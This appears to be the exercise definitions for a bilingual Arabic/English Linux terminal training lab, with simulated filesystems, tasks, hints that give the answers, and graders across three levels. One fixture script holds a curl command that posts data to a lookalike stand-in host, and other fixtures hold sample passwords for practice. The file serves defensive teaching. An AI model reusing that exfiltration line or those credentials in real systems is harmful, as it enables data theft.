# -*- coding: utf-8 -*-
"""The graded lab: 3 levels × 8 exercises, every one solved inside the tab.

Each exercise carries its own filesystem tree, a task, a hint, an optional
lesson link, and a machine-checkable test:
  ran       a command matching a pattern was typed
  perm      a file's permissions equal a mode (600, 644, 700, 755)
  exists    a path exists
  gone      a path no longer exists
  contains  a file holds a string
  lines     a file has exactly N lines
"""


def _d(children):
    return {"type": "dir", "children": children}


def _root(children, **extra):
    d = {"type": "dir", "children": children}
    d.update(extra)
    return d


def _f(text, perm="-rw-r--r--"):
    return {"type": "file", "content": text, "perm": perm}


def tree(**kw):
    """home/<user> plus whatever files the exercise needs."""
    files = kw.pop("files", {})
    home = _d(files)
    return _root({"home": _d({"@": home})}, **kw)


def with_home(user, files, **kw):
    return _root({"home": _d({user: _d(files)})}, **kw)


EXERCISES = [
    # ------------------------------------------------ level 1 — basics
    {
        "id": "l1-pwd", "level": 1, "lesson": "terminal",
        "title_ar": "أين أنت؟", "title_en": "Where are you?",
        "mission_ar": "اطبع المسار الكامل للمجلد الذي أنت فيه الآن.",
        "mission_en": "Print the full path of the folder you are in.",
        "hint_ar": "اسم الأمر الذي يطبع المسار مكوّن من ثلاثة أحرف.",
        "hint_en": "The command that prints your path is three letters.",
        "test": {"type": "ran", "match": "^pwd$"},
        "fs": lambda u: with_home(u, {"notes.txt": _f("x\n")}),
    },
    {
        "id": "l1-cd", "level": 1, "lesson": "terminal",
        "title_ar": "ادخل المجلد", "title_en": "Enter the folder",
        "mission_ar": "يوجد مجلد اسمه <code>work</code> داخل مجلدك الرئيسي. ادخله.",
        "mission_en": "There is a folder called <code>work</code> in your home. Go into it.",
        "hint_ar": "<code>cd</code> متبوعًا باسم المجلد.",
        "hint_en": "<code>cd</code> followed by the folder name.",
        "test": {"type": "ran", "match": "^cd (work|~/work)$"},
        "fs": lambda u: with_home(u, {"work": _d({"a.txt": _f("1\n")})}),
    },
    {
        "id": "l1-ls", "level": 1, "lesson": "terminal",
        "title_ar": "اعرض المحتوى", "title_en": "See what is inside",
        "mission_ar": "داخل المجلد <code>work</code> ملفات مخفية. اعرض كل ما فيه بالتفاصيل.",
        "mission_en": "The folder <code>work</code> has hidden files. List everything in it, with details.",
        "hint_ar": "<code>ls -la</code> داخل المجلد.",
        "hint_en": "<code>ls -la</code> inside the folder.",
        "test": {"type": "ran", "match": "^ls -(la|al)$"},
        "fs": lambda u: with_home(u, {"work": _d({".secret": _f("KOD{x}\n"), "a.txt": _f("1\n")})}),
    },
    {
        "id": "l1-cat", "level": 1, "lesson": "terminal",
        "title_ar": "اقرأ الملف المخفي", "title_en": "Read the hidden file",
        "mission_ar": "افتح الملف المخفي الذي وجدته في <code>work</code> واقرأ ما فيه.",
        "mission_en": "Open the hidden file you found in <code>work</code> and read it.",
        "hint_ar": "يبدأ الاسم بنقطة: <code>.secret</code>",
        "hint_en": "The name starts with a dot: <code>.secret</code>",
        "test": {"type": "ran", "match": "^cat .*\\.secret$"},
        "fs": lambda u: with_home(u, {"work": _d({".secret": _f("KOD{x}\n")})}),
    },
    {
        "id": "l1-grep", "level": 1, "lesson": "grep",
        "title_ar": "اعثر على السطر", "title_en": "Find the line",
        "mission_ar": "داخل <code>auth.log</code> محاولات دخول فاشلة. اعرض السطور التي تحتوي على <code>Failed</code>.",
        "mission_en": "Inside <code>auth.log</code> there are failed logins. Show the lines containing <code>Failed</code>.",
        "hint_ar": "<code>grep Failed auth.log</code>",
        "hint_en": "<code>grep Failed auth.log</code>",
        "test": {"type": "ran", "match": "^grep (.*)?Failed"},
        "fs": lambda u: with_home(u, {"auth.log": _f("Accepted for a\nFailed for root\nFailed for admin\n")}),
    },
    {
        "id": "l1-chmod", "level": 1, "lesson": "users",
        "title_ar": "الغلطة الصغيرة: مفتاح مكشوف", "title_en": "Small mistake: the key is exposed",
        "mission_ar": "ملف <code>id_rsa</code> صلاحياته مفتوحة للجميع. اضبطها بحيث يقرأ ويكتب المالك فقط (٦٠٠).",
        "mission_en": "A file <code>id_rsa</code> is readable by everyone. Fix it so only the owner reads and writes (600).",
        "hint_ar": "<code>chmod 600 id_rsa</code>",
        "hint_en": "<code>chmod 600 id_rsa</code>",
        "test": {"type": "perm", "path": "/home/{user}/id_rsa", "mode": "600"},
        "fs": lambda u: with_home(u, {"id_rsa": _f("PRIVATE\n", "-rwxrwxrwx")}),
    },
    {
        "id": "l1-rm", "level": 1, "lesson": "users",
        "title_ar": "الغلطة الصغيرة: ملف في المكان الخطأ", "title_en": "Small mistake: a file in the wrong place",
        "mission_ar": "ملف <code>passwords.txt</code> في مجلد لا يخصّه، وأي مستخدم يستطيع قراءته. احذفه.",
        "mission_en": "A file <code>passwords.txt</code> sits in a shared folder where anyone can read it. Delete it.",
        "hint_ar": "<code>rm passwords.txt</code>",
        "hint_en": "<code>rm passwords.txt</code>",
        "test": {"type": "gone", "path": "/srv/share/passwords.txt"},
        "fs": lambda u: _root({"srv": _d({"share": _d({"passwords.txt": _f("admin:1234\n"), "readme.txt": _f("hi\n")})}),
                              "home": _d({u: _d({})})}),
    },
    {
        "id": "l1-mkdir", "level": 1, "lesson": "terminal",
        "title_ar": "رتّب ملفاتك", "title_en": "Organise your work",
        "mission_ar": "أنشئ مجلدًا اسمه <code>backup</code> داخل مجلدك الرئيسي.",
        "mission_en": "Create a folder called <code>backup</code> in your home.",
        "hint_ar": "<code>mkdir backup</code>",
        "hint_en": "<code>mkdir backup</code>",
        "test": {"type": "exists", "path": "/home/{user}/backup"},
        "fs": lambda u: with_home(u, {}),
    },

    # ------------------------------------------------ level 2 — every day
    {
        "id": "l2-ps", "level": 2, "lesson": "processes",
        "title_ar": "العملية التي تستهلك المعالج", "title_en": "The process eating the CPU",
        "mission_ar": "هناك عملية تستهلك ٩٨٪ من المعالج. اعرف رقمها ثم أنهِها.",
        "mission_en": "One process is running at 98% CPU. Find its number and kill it.",
        "hint_ar": "<code>ps aux</code> ثم <code>kill 4417</code>",
        "hint_en": "<code>ps aux</code> then <code>kill 4417</code>",
        "test": {"type": "ps-gone", "pid": 4417},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _ps=[
            {"user": "root", "pid": 1, "cpu": "0.0", "mem": "0.1", "cmd": "/sbin/init"},
            {"user": u, "pid": 2210, "cpu": "0.1", "mem": "0.9", "cmd": "python3 sync.py"},
            {"user": u, "pid": 4417, "cpu": "98.4", "mem": "72.1", "cmd": "miner --pool x"},
        ]),
    },
    {
        "id": "l2-systemctl", "level": 2, "lesson": "processes",
        "title_ar": "الخدمة متوقفة", "title_en": "The service is down",
        "mission_ar": "خدمة <code>nginx</code> متوقفة. اعرض حالتها ثم شغّلها.",
        "mission_en": "The <code>nginx</code> service is down. Check it, then start it.",
        "hint_ar": "<code>systemctl status nginx</code> ثم <code>systemctl restart nginx</code>",
        "hint_en": "<code>systemctl status nginx</code> then <code>systemctl restart nginx</code>",
        "test": {"type": "unit", "name": "nginx", "state": "running"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _units={
            "nginx": {"desc": "A high performance web server", "state": "stopped"},
        }),
    },
    {
        "id": "l2-df", "level": 2, "lesson": "disks",
        "title_ar": "القرص ممتلئ", "title_en": "The disk is full",
        "mission_ar": "اعرض المساحة على الأقسام، واعرف أي قسم قارب على الامتلاء.",
        "mission_en": "Look at the space on each partition and find the one nearly full.",
        "hint_ar": "<code>df -h</code>",
        "hint_en": "<code>df -h</code>",
        "test": {"type": "ran", "match": "^df -h$"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _disks=[
            {"fs": "/dev/sda1", "size": "25G", "used": "11G", "avail": "13G", "use": "46%", "mount": "/"},
            {"fs": "/dev/sda2", "size": "50G", "used": "49G", "avail": "0.2G", "use": "99%", "mount": "/var"},
        ]),
    },
    {
        "id": "l2-ufw", "level": 2, "lesson": "firewall",
        "title_ar": "الغلطة الصغيرة: قاعدة بيانات مكشوفة", "title_en": "Small mistake: a database on the internet",
        "mission_ar": "قاعدة البيانات مفتوحة للعالم على المنفذ ٣٣٠٦. احذف هذه القاعدة من ufw.",
        "mission_en": "The database is open to the whole world on port 3306. Remove that firewall rule.",
        "hint_ar": "<code>sudo ufw delete allow 3306</code>",
        "hint_en": "<code>sudo ufw delete allow 3306</code>",
        "test": {"type": "ufw-gone", "port": 3306},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _ufw=[
            {"to": "22/tcp", "action": "ALLOW", "from": "Anywhere"},
            {"to": "3306/tcp", "action": "ALLOW", "from": "Anywhere"},
        ]),
    },
    {
        "id": "l2-ssh", "level": 2, "lesson": "ssh",
        "title_ar": "مفتاح SSH جديد", "title_en": "A new SSH key",
        "mission_ar": "أنشئ مفتاحًا جديدًا في <code>~/.ssh</code> باسم <code>kod</code>.",
        "mission_en": "Create a new key in <code>~/.ssh</code> called <code>kod</code>.",
        "hint_ar": "<code>ssh-keygen -t ed25519 -f ~/.ssh/kod</code>",
        "hint_en": "<code>ssh-keygen -t ed25519 -f ~/.ssh/kod</code>",
        "test": {"type": "exists", "path": "/home/{user}/.ssh/kod"},
        "fs": lambda u: _root({"home": _d({u: _d({".ssh": _d({})})})}),
    },
    {
        "id": "l2-sed", "level": 2, "lesson": "bash-02",
        "title_ar": "الغلطة الصغيرة: $0 بدل $1", "title_en": "Small mistake: $0 instead of $1",
        "mission_ar": "السكربت <code>count.sh</code> يعدّ نفسه بدل الملف المعطى له. صحّح السطر: اجعل <code>$0</code> تصبح <code>$1</code>.",
        "mission_en": "The script <code>count.sh</code> counts itself instead of the file you give it. Fix the line: make <code>$0</code> into <code>$1</code>.",
        "hint_ar": "<code>sed -i 's/$0/$1/' count.sh</code>",
        "hint_en": "<code>sed -i 's/$0/$1/' count.sh</code>",
        "test": {"type": "contains", "path": "/home/{user}/count.sh", "text": "file=\"$1\""},
        "fs": lambda u: with_home(u, {"count.sh": _f("#!/bin/bash\nfile=\"$0\"\nwc -l \"$file\"\n")}),
    },
    {
        "id": "l2-journal", "level": 2, "lesson": "logs",
        "title_ar": "أي خدمة فشلت؟", "title_en": "Who fell over?",
        "mission_ar": "اعرض الأخطاء فقط في السجل، واعرف أي خدمة فشلت.",
        "mission_en": "Read the errors only in the log and find which service failed.",
        "hint_ar": "<code>journalctl -p err</code>",
        "hint_en": "<code>journalctl -p err</code>",
        "test": {"type": "ran", "match": "^journalctl -p err"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _journal=[
            {"unit": "ssh", "prio": "info", "line": "Dec 20 09:14:02 kod sshd[812]: Server listening on port 22."},
            {"unit": "backup", "prio": "err", "line": "Dec 20 03:00:04 kod backup.service: Failed with result 'exit-code'."},
        ]),
    },
    {
        "id": "l2-cron", "level": 2, "lesson": "backup",
        "title_ar": "الغلطة الصغيرة: كل دقيقة", "title_en": "Small mistake: every minute",
        "mission_ar": "في جدول cron مهمة تعمل كل دقيقة وتُبطئ الجهاز. اقرأ الجدول واعرف اسم السكربت الذي يفعل ذلك.",
        "mission_en": "The cron table runs a job every minute and stalls the machine. Read the table and find the script doing it.",
        "hint_ar": "<code>crontab -l</code>",
        "hint_en": "<code>crontab -l</code>",
        "test": {"type": "ran", "match": "^crontab -l$"},
        "fs": lambda u: _root({"home": _d({u: _d({})})},
                              _cron="# m h dom mon dow command\n0 3 * * *   /usr/local/bin/backup.sh\n* * * * *   /home/" + u + "/sync.sh"),
    },

    # ------------------------------------------------ level 3 — security
    {
        "id": "l3-nmap", "level": 3, "lesson": "nmap",
        "title_ar": "فحص المختبر", "title_en": "Scan the lab",
        "mission_ar": "افحص جهاز المختبر <code>192.168.56.20</code>، وانظر إلى المنفذ ٨٠٨٠.",
        "mission_en": "Scan the lab machine <code>192.168.56.20</code> and look at port 8080.",
        "hint_ar": "<code>nmap 192.168.56.20</code>",
        "hint_en": "<code>nmap 192.168.56.20</code>",
        "test": {"type": "ran", "match": "^nmap 192\\.168\\.56\\.20$"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _nmap={"192.168.56.20": [
            {"port": "22/tcp", "state": "open", "service": "ssh"},
            {"port": "8080/tcp", "state": "open", "service": "http-proxy"},
        ]}),
    },
    {
        "id": "l3-dig", "level": 3, "lesson": "dns",
        "title_ar": "من الاسم إلى العنوان", "title_en": "A name to an address",
        "mission_ar": "اعرف عنوان <code>kod-lab.example</code> من الـDNS.",
        "mission_en": "Resolve <code>kod-lab.example</code> from DNS.",
        "hint_ar": "<code>dig kod-lab.example +short</code>",
        "hint_en": "<code>dig kod-lab.example +short</code>",
        "test": {"type": "ran", "match": "^dig kod-lab\\.example"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _dns={"kod-lab.example": {"ip": "203.0.113.44"}}),
    },
    {
        "id": "l3-ptr", "level": 3, "lesson": "osint",
        "title_ar": "الترجمة العكسية", "title_en": "The reverse lookup",
        "mission_ar": "أجرِ ترجمة عكسية للعنوان <code>203.0.113.44</code>.",
        "mission_en": "Reverse-look up <code>203.0.113.44</code>.",
        "hint_ar": "<code>dig -x 203.0.113.44</code>",
        "hint_en": "<code>dig -x 203.0.113.44</code>",
        "test": {"type": "ran", "match": "^dig -x 203\\.0\\.113\\.44$"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _dns={"PTR:203.0.113.44": {"ip": "kod-lab.example"}}),
    },
    {
        "id": "l3-pcap", "level": 3, "lesson": "wireshark",
        "title_ar": "كلمة سر مكشوفة", "title_en": "A password in the traffic",
        "mission_ar": "افتح اللقطة <code>capture.pcap</code> واعرض كلمة السر المارّة على HTTP.",
        "mission_en": "Open the capture <code>capture.pcap</code> and find the password travelling over HTTP.",
        "hint_ar": "<code>tcpdump -r capture.pcap</code>",
        "hint_en": "<code>tcpdump -r capture.pcap</code>",
        "test": {"type": "ran", "match": "^tcpdump -r capture\\.pcap$"},
        "fs": lambda u: _root({"home": _d({u: _d({"capture.pcap": _f("POST /login HTTP/1.1\nuser=admin&pass=Summer2026!\n")})})},
                              _pcap=["09:41:07.882 IP 192.168.56.10.51424 > 192.168.56.20.80: Flags [P.]",
                                     "        POST /login HTTP/1.1",
                                     "        user=admin&pass=Summer2026!"]),
    },
    {
        "id": "l3-verify", "level": 3, "lesson": "gpg",
        "title_ar": "هل التوقيع سليم؟", "title_en": "Is the signature good?",
        "mission_ar": "تحقّق من توقيع <code>note.txt</code>.",
        "mission_en": "Check the signature on <code>note.txt</code>.",
        "hint_ar": "<code>gpg --verify note.txt</code>",
        "hint_en": "<code>gpg --verify note.txt</code>",
        "test": {"type": "ran", "match": "^gpg --verify note\\.txt$"},
        "fs": lambda u: _root({"home": _d({u: _d({"note.txt": _f("ok\n")})})},
                              _gpg={"note.txt": {"good": True, "from": "Kod Training Key"}}),
    },
    {
        "id": "l3-chmod-logs", "level": 3, "lesson": "users",
        "title_ar": "الغلطة الصغيرة: سجل مكشوف للجميع", "title_en": "Small mistake: a world-readable log",
        "mission_ar": "السجل <code>app.log</code> يحتوي بيانات مستخدمين وصلاحياته مفتوحة للجميع. اجعلها للمالك والمجموعة فقط (٦٤٠).",
        "mission_en": "The log <code>app.log</code> holds user data and everyone can read it. Make it owner and group only (640).",
        "hint_ar": "<code>chmod 640 app.log</code>",
        "hint_en": "<code>chmod 640 app.log</code>",
        "test": {"type": "perm", "path": "/var/log/app.log", "mode": "640"},
        "fs": lambda u: _root({"var": _d({"log": _d({"app.log": _f("user=a@x\n", "-rw-r--r--")})}),
                              "home": _d({u: _d({})})}),
    },
    {
        "id": "l3-sed-key", "level": 3, "lesson": "phishing",
        "title_ar": "الغلطة الصغيرة: نطاق مزيّف", "title_en": "Small mistake: a lookalike domain",
        "mission_ar": "هناك سكربت يرسل البيانات إلى <code>ubntu-secure.example</code>. صحّحه إلى النطاق الصحيح <code>ubuntu.com</code>.",
        "mission_en": "A script sends data to <code>ubntu-secure.example</code>. Fix it to the real domain <code>ubuntu.com</code>.",
        "hint_ar": "<code>sed -i 's/ubntu-secure.example/ubuntu.com/' send.sh</code>",
        "hint_en": "<code>sed -i 's/ubntu-secure.example/ubuntu.com/' send.sh</code>",
        "test": {"type": "contains", "path": "/home/{user}/send.sh", "text": "https://ubuntu.com/upload"},
        "fs": lambda u: with_home(u, {"send.sh": _f("#!/bin/bash\ncurl -X POST https://ubntu-secure.example/upload\n")}),
    },
    {
        "id": "l3-audit", "level": 3, "lesson": "auth",
        "title_ar": "حساب بلا كلمة سر", "title_en": "An account with no password",
        "mission_ar": "اعرض حالة الحسابات، واعثر على الحساب الذي بلا كلمة سر.",
        "mission_en": "Look at the account states and find the account with no password.",
        "hint_ar": "<code>sudo passwd -S</code>",
        "hint_en": "<code>sudo passwd -S</code>",
        "test": {"type": "ran", "match": "^sudo passwd -S"},
        "fs": lambda u: _root({"home": _d({u: _d({})})}, _passwd=[
            {"user": "root", "status": "P", "date": "2026-11-02", "days": 0, "warn": 7, "max": 99999},
            {"user": "guest", "status": "NP", "date": "", "days": "", "warn": "", "max": ""},
        ]),
    },
]

LEVELS = {
    1: ("المستوى ١ — الأساسيات", "Level 1 — the basics"),
    2: ("المستوى ٢ — كل يوم", "Level 2 — every day"),
    3: ("المستوى ٣ — الأمان", "Level 3 — security"),
}
